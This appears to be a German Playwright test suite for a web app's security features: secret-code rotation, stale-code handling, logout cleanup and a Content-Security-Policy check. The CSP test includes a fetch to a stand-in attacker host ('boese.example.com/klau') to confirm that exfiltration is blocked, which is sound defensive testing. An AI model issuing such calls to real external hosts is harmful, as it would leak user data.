// Sicherheit: Code wechseln, abmelden, alter Code, Content-Security-Policy
'use strict';
const { test, expect } = require('./fixtures');
const { CODE } = require('./attrappe');

test.describe('Sicherheit', () => {
  test('Geheimcode wechseln: neuer Code wird gespeichert und weiter benutzt, Termine bleiben', async ({ page, ap, backend }) => {
    await ap.oeffnen();
    page.on('dialog', (d) => d.accept());
    await page.locator('#themaKnopf').click();
    await page.getByRole('button', { name: 'Geheimcode wechseln' }).click();
    await expect(page.locator('#toast')).toContainText('Neuer Code ist aktiv');
    const k = await page.evaluate(() => localStorage.getItem('ap_k'));
    expect(k).toBe(backend.code); expect(k).not.toBe(CODE);
    expect(await page.evaluate(() => document.cookie)).toContain('ap_k=' + backend.code);
    // nächste Anfrage geht mit dem neuen Code durch
    await page.keyboard.press('Escape');
    await ap.schreiben('Morgen 15 Uhr Training');
    await expect(ap.letzteApBlase()).toContainText('Training');
    expect(backend.anfragen.at(-1).k).toBe(backend.code);
    await expect(page.locator('body')).not.toHaveClass(/ohne-code/);
  });

  test('anderes Gerät mit altem Code: zurück zur Einrichtung mit Hinweis auf die Mail', async ({ page, ap, backend }) => {
    backend.altCode = CODE; backend.code = 'NEUERCODE0123456789abcdefXYZ';
    await ap.oeffnen();
    await expect(page.locator('body')).toHaveClass(/ohne-code/);
    await expect(page.locator('#einrHinweis')).toContainText('Code wurde gewechselt');
  });

  test('hier abmelden: Code, Verlauf und Zwischenspeicher weg, Design bleibt', async ({ page, ap }) => {
    await ap.oeffnen();
    await ap.schreiben('Morgen 15 Uhr Training');
    await expect(ap.letzteApBlase()).toContainText('Training');
    await page.evaluate(() => localStorage.setItem('ap_thema', 'aurora'));
    page.on('dialog', (d) => d.accept());
    await page.locator('#themaKnopf').click();
    await page.getByRole('button', { name: 'Hier abmelden' }).click();
    await page.waitForLoadState('domcontentloaded');
    await expect(page.locator('body')).toHaveClass(/ohne-code/);
    const rest = await page.evaluate(() => Object.keys(localStorage).filter((n) => n.indexOf('ap_') === 0));
    expect(rest.filter((n) => !/^ap_(thema|modus|akzent|groesse|kalmodus|willkommen|neu|tagesplan|test_init|c_konto)$/.test(n))).toEqual([]);
    expect(rest).toContain('ap_thema');
    expect(await page.evaluate(() => document.cookie)).not.toContain('ap_k=');
  });

  test('Content-Security-Policy: App läuft ohne Verstöße, fremde Server sind gesperrt', async ({ page, ap }) => {
    const verstoesse = [];
    await page.exposeFunction('meldeVerstoss', (v) => verstoesse.push(v));
    await page.addInitScript(() => document.addEventListener('securitypolicyviolation', (e) => window.meldeVerstoss(e.violatedDirective + ' ' + e.blockedURI)));
    await ap.oeffnen();
    await ap.schreiben('Morgen 15 Uhr Training');
    await expect(ap.letzteApBlase()).toContainText('Training');
    await ap.ansicht('kal'); await ap.ansicht('einkauf'); await ap.ansicht('chat');
    expect(verstoesse).toEqual([]);
    const fremd = await page.evaluate(() => fetch('https://boese.example.com/klau?x=1').then(() => 'durch', () => 'gesperrt'));
    expect(fremd).toBe('gesperrt');
    await expect.poll(() => verstoesse.some((v) => /connect-src/.test(v))).toBe(true);
  });
});
